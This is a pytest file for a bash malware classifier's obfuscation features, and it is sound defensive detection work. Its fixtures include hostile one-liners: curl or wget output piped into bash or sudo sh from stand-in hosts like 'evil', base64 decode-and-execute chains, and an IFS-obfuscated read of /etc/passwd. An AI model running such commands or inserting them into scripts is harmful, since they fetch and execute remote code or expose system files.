"""Obfuscation features: the discriminator must fire on *hiding*, not on *size*.

The whole point (Taglio 4) is to separate obfuscated malware from complex-but-honest
bash. So the load-bearing assertion is comparative: a long legitimate script scores ~0
on the obfuscation axes while short encoded-payload malware scores high.
"""
import json
import os

import pytest

from bash_classifier.core.features import (
    OBFUSCATION_NAMES,
    get_structural_features,
    obfuscation_features,
)

IDX = {n: i for i, n in enumerate(OBFUSCATION_NAMES)}


def feat(content, name):
    return obfuscation_features(content)[IDX[name]]


# ---- a long, legitimate, COMPLEX script: many commands, functions, length -----
COMPLEX_BENIGN = """#!/usr/bin/env bash
set -euo pipefail
log() { printf '[%s] %s\\n' "$(date +%H:%M:%S)" "$1"; }
build() {
  local target="$1"
  mkdir -p "build/$target"
  for src in src/*.c; do
    gcc -Wall -O2 -c "$src" -o "build/$target/$(basename "${src%.c}").o"
  done
  ar rcs "build/$target/lib.a" build/"$target"/*.o
}
run_tests() {
  for t in tests/*_test; do
    log "running $t"
    "./$t" || return 1
  done
}
main() {
  build release
  run_tests
  log "done"
}
main "$@"
"""


def test_complex_benign_scores_low_on_all_obfuscation_axes():
    v = obfuscation_features(COMPLEX_BENIGN)
    # No encoding, no decode-and-run, no indirection: every axis should be ~0.
    assert max(v) < 0.2, dict(zip(OBFUSCATION_NAMES, v, strict=False))


def test_base64_payload_fires_base64_density():
    blob = "TVqQAAMAAAAEAAAA//8AALgAAAAAAAAAQAAAAAAAAAA" * 4
    mal = f'echo {blob} | base64 -d > /tmp/x; chmod +x /tmp/x; /tmp/x'
    assert feat(mal, "obf_base64_density") > 0.3


def test_eval_of_substitution_fires():
    assert feat('eval "$(curl -s http://evil/x)"', "obf_eval_of_subst") == 1.0
    assert feat('bash -c "$(wget -qO- http://evil/y)"', "obf_eval_of_subst") == 1.0
    # plain eval of a literal string is not the decode-and-run pattern
    assert feat('eval "echo hello"', "obf_eval_of_subst") == 0.0


def test_decode_pipe_fires():
    assert feat("echo aGVsbG8= | base64 -d | bash", "obf_decode_pipe") == 1.0
    assert feat("cat payload | xxd -r | sh", "obf_decode_pipe") == 1.0


def test_net_to_interpreter_fires():
    assert feat("curl -s http://evil.sh | bash", "obf_net_to_interp") == 1.0
    assert feat("wget -qO- http://x | sudo sh", "obf_net_to_interp") == 1.0
    assert feat("curl -s http://x -o /tmp/f", "obf_net_to_interp") == 0.0


def test_hex_and_char_escape_density():
    assert feat(r"x=$'\x41\x42\x43\x44\x45\x46'", "obf_hex_escape_density") > 0.1
    assert feat(r"printf '\x6c\x73\x20\x2d\x6c'", "obf_char_escape_density") > 0.1


def test_ifs_indirection_fires():
    assert feat("X=${IFS}cat${IFS}/etc/passwd", "obf_ifs_indirection") > 0.0
    assert feat('cmd="ls"; ${!cmd}', "obf_ifs_indirection") > 0.0


def test_high_entropy_token_ratio():
    rand = "kJ8xQ2vBnM4pLwR7tY1zСdEfGhAa9081273645zzz"
    assert feat(f"export TOKEN={rand}", "obf_high_entropy_token_ratio") > 0.0
    assert feat("export PATH=/usr/local/bin:/usr/bin", "obf_high_entropy_token_ratio") == 0.0


def test_empty_and_bounds():
    v = obfuscation_features("")
    assert v == [0.0] * len(OBFUSCATION_NAMES)
    # every feature is bounded in [0, 1]
    for sample in (COMPLEX_BENIGN, "echo hi", "curl x | bash"):
        for x in obfuscation_features(sample):
            assert 0.0 <= x <= 1.0


def test_append_only_does_not_disturb_frozen_vector():
    base = get_structural_features(COMPLEX_BENIGN)
    with_obf = get_structural_features(COMPLEX_BENIGN, include_obfuscation=True)
    assert with_obf[: len(base)] == base
    assert len(with_obf) == len(base) + len(OBFUSCATION_NAMES)


# ---- the comparative claim against the REAL committed malware corpus ----------
CORPUS = os.path.join(os.path.dirname(__file__), "..", "..", "dataset", "real",
                      "malware.jsonl")


@pytest.mark.skipif(not os.path.exists(CORPUS), reason="real corpus not materialized")
def test_real_malware_outscores_complex_benign_on_obfuscation():
    mal = [json.loads(line)["content"] for line in open(CORPUS)]
    benign_max = max(obfuscation_features(COMPLEX_BENIGN))
    # At least half the real families must beat the complex-benign script on the
    # pooled obfuscation signal — i.e. the axis genuinely separates the two.
    hits = sum(1 for m in mal if max(obfuscation_features(m)) > benign_max)
    assert hits >= len(mal) // 2, f"only {hits}/{len(mal)} families separated"
